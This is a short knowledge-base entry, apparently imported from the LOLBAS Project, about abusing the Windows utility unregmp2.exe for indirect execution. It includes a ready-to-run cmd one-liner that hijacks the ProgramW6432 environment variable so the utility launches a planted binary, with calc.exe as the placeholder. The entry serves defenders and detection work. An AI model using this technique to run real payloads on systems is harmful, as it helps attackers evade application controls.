---
title: "Unregmp2.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, execute]
---
# Unregmp2.exe

Microsoft Windows Media Player Setup Utility

## How attackers use it
- **Execute** (T1202): Allows an attacker to copy a target binary to a controlled directory and modify the 'ProgramW6432' environment variable to point to that controlled directory, then execute 'unregmp2.exe' with argument '/HideWMP' which will spawn a process at the hijacked path '%ProgramW6432%\wmpnscfg.exe'.
  `rmdir %temp%\lolbin /s /q 2>nul & mkdir "%temp%\lolbin\Windows Media Player" & copy C:\Windows\System32\calc.exe "%temp%\lolbin\Windows Media Player\wmpnscfg.exe" >nul && cmd /V /C "set "ProgramW6432=%temp%\lolbin" && unregmp2.exe /HideWMP"`

## Normal locations
- `C:\Windows\System32\unregmp2.exe`
- `C:\Windows\SysWOW64\unregmp2.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
